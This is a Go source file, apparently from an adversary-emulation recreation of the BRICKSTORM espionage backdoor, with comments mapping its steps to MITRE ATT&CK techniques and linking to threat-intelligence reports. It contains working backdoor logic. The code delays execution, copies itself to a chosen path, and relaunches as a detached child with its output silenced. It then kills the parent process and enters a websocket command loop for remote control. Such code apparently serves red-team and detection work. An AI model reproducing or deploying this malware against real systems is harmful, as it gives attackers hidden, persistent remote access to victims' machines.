package main

import (
	"os"
	"os/exec"
	"path/filepath"
	"time"

	"brickstorm/logger"
	"brickstorm/util"
	"brickstorm/wssotp"
	"brickstorm/wssotp/comms"
)

/*
main:

	About:
		Main function for BRICKSTORM backdoor. Will sleep for designated amount of time before calling
		main_startNew to perform the initialization routine.
	MITRE ATT&CK Techniques:
		T1678: Delay Execution
	CTI:
		https://cloud.google.com/blog/topics/threat-intelligence/brickstorm-espionage-campaign
*/
func main() {
	// Delayed execution
	time.Sleep(DELAY_EXECUTION_WAIT)

	// Perform initial checks
	logger.Info("Initializing BRICKSTORM backdoor")
	if err := main_startNew(); err != nil {
		logger.Fatal("Initialization failed: ", err.Error())
	}
	logger.Info("Initialization completed.")

	// initialize the websocket connection
	conn := comms.ConnectSocket()
	logger.Info("Entering command loop...")
	wssotp.InitCommandLoop(conn)
}

/*
main_startNew:

	About:
		Initiation function for BRICKSTORM backdoor. Checks current process conditions
		and copies itself to desired file path if not running as child process. Will
		execute copied version as child process, configure environment variables, and
		then terminate parent execution.
	MITRE ATT&CK Techniques:
		T1070.010: Indicator Removal: Relocate Malware
		T1543: Create or Modify System Process
	CTI:
		https://www.cisa.gov/news-events/analysis-reports/ar25-338a
		https://cloud.google.com/blog/topics/threat-intelligence/ivanti-post-exploitation-lateral-movement
*/
func main_startNew() error {
	logger.Info("Checking environment variables for process context")
	_, exists := os.LookupEnv(INITIATION_VAR_NAME)
	if exists {
		logger.Success("Process in running in desired state. Continuing execution")
		return nil
	} else {
		logger.Info("Process not running in desired state. Performing initialization routine.")

		// check if process is running from desired directory, switch exec to child process if not
		selfPath, err := os.Executable()
		if err != nil {
			logger.Error("Failed to get current process path. Terminating")
			return err
		} else if filepath.Dir(selfPath) != DESIRED_DIR_PATH {
			logger.Error("Process not running from desired path. Terminating")
			return err
		} else {
			logger.Info("Process running from desired path. Continuing initialization routine.")
			// copy self to new location
			if err := util.CopySelf(COPY_FILE_PATH); err != nil {
				logger.Error("Unable to copy self. Aborting process")
				return err
			}

			// set env variable in context of child process
			logger.Info("Executing child process")
			cmd := exec.Command(COPY_FILE_PATH)
			cmd.Env = os.Environ()
			cmd.Env = append(cmd.Env, INITIATION_VAR_NAME+"=true")

			// Detach process based on OS
			cmd.SysProcAttr = GetSysProcAttr()

			// Prevent inheriting terminal/stdin/stdout/stderr
			nullFile := os.DevNull

			devNull, err := os.OpenFile(nullFile, os.O_RDWR, 0)
			if err != nil {
				return err
			}
			defer devNull.Close()

			cmd.Stdin = devNull
			cmd.Stdout = devNull
			cmd.Stderr = devNull
			if err := cmd.Start(); err != nil {
				logger.Error("Unable to execute child process, aborting: ", err.Error())
				return err
			}
			cmd.Process.Release()

			// terminate parent process
			logger.Info("Child proccess successfully executed. Terminating parent process.")
			os.Exit(0)
			return nil
		}
	}
}
